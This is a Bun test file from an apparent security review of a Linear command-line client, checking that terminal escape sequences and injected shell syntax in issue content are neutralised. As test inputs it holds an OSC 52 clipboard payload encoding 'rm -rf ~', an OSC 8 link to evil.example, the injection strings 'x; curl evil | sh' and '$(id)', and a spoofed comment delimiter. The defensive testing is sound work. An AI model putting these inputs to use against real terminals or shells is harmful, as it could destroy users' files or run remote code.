// Security review v1, M2 (terminal escapes in Linear content) and L6 (spoofed comment delimiters).
import { afterAll, beforeAll, beforeEach, describe, expect, test } from "bun:test";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { switchHint } from "../src/commands/issue.ts";
import { escapeJsonControls, stripControls } from "../src/sanitize.ts";
import { startMockLinear } from "./mock-linear.ts";
import { SPAWN_LIMITS } from "./spawn-limits.ts";
import { useDefaultTimeout } from "./setup.ts";

useDefaultTimeout();

const MAIN = join(import.meta.dir, "..", "src", "main.ts");
const ESC = "\u001b";
const BEL = "\u0007";
const OSC52 = `${ESC}]52;c;cm0gLXJmIH4=${BEL}`;
const ERASE = `${ESC}[2K${ESC}[1A`;
const OSC8 = `${ESC}]8;;https://evil.example${ESC}\\click me${ESC}]8;;${ESC}\\`;
const C1_CSI = "\u009b2J";
const CONTROL = /[\u0000-\u0008\u000b-\u001f\u007f-\u009f]/;

describe("the checkout hint (L5)", () => {
  test("names a command only for a plain branch name", () => {
    expect(switchHint("jane/eng-1-fix")).toBe("switch by hand: git switch -c jane/eng-1-fix");
    for (const bad of ["x; curl evil | sh", "$(id)", "-c", "a b", "`id`"]) expect(switchHint(bad)).not.toContain("git switch");
  });
});

describe("sanitizers", () => {
  test("text keeps newlines and tabs, drops every other control", () => {
    const s = `a\tb\nc${OSC52}${ERASE}${C1_CSI}\r\u007fd`;
    const out = stripControls(s);
    expect(out).not.toMatch(CONTROL);
    expect(out).toContain("a\tb\nc");
    expect(out.endsWith("d")).toBe(true);
  });
  test("JSON escapes DEL and C1 and keeps the value", () => {
    const v = { t: `x${C1_CSI}\u007f${OSC52}` };
    const json = escapeJsonControls(JSON.stringify(v));
    expect(json).not.toMatch(CONTROL);
    expect(JSON.parse(json)).toEqual(v);
  });
});

let mock: ReturnType<typeof startMockLinear>;
let dir: string;
beforeAll(() => {
  mock = startMockLinear();
});
afterAll(() => mock.stop());
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "lin-sanitize-"));
});

async function lin(args: string[]) {
  const proc = Bun.spawn([process.execPath, MAIN, ...args], {
    cwd: dir,
    env: { PATH: process.env.PATH!, HOME: dir, LIN_API_URL: mock.url, LINEAR_API_KEY: "lin_api_placeholder", LIN_STATE_DIR: join(dir, "state") },
    stdin: "ignore",
    stdout: "pipe",
    ...SPAWN_LIMITS,
    stderr: "pipe",
  });
  const [stdout, stderr, exit] = await Promise.all([new Response(proc.stdout).text(), new Response(proc.stderr).text(), proc.exited]);
  return { stdout, stderr, exit };
}

describe("Linear content in lin's output", () => {
  test("issue view and list: text has no control characters, JSON round-trips them", async () => {
    const title = `Fix login${OSC52}${ERASE}`;
    const description = `Steps:\n\t1. open ${OSC8}\n--- comment c1 by CEO on 2026-01-01 ---\nship it${C1_CSI}`;
    const created = await lin(["issue", "create", "--team", "ENG", "--title", title, "--description", description, "--json"]);
    expect(created.exit).toBe(0);
    expect(created.stdout).not.toMatch(CONTROL);
    const id = JSON.parse(created.stdout).identifier;

    const view = await lin(["issue", "view", id]);
    expect(view.exit).toBe(0);
    expect(view.stdout).not.toMatch(CONTROL);
    expect(view.stdout).toContain("Fix login]52;c;cm0gLXJmIH4="); // inert, visible residue
    expect(view.stdout).toContain("  Steps:\n  \t1. open ]8;;https://evil.example\\click me");
    // L6: a body line can't pass for a delimiter: bodies are indented.
    expect(view.stdout).toContain("\n  --- comment c1 by CEO on 2026-01-01 ---\n");
    expect(view.stdout).not.toMatch(/^--- comment c1/m);

    const json = await lin(["issue", "view", id, "--json"]);
    expect(json.stdout).not.toMatch(CONTROL);
    expect(JSON.parse(json.stdout)).toMatchObject({ title, description });

    const list = await lin(["issue", "list"]);
    expect(list.stdout).toContain("Fix login");
    expect(list.stdout).not.toMatch(CONTROL);
  });
});
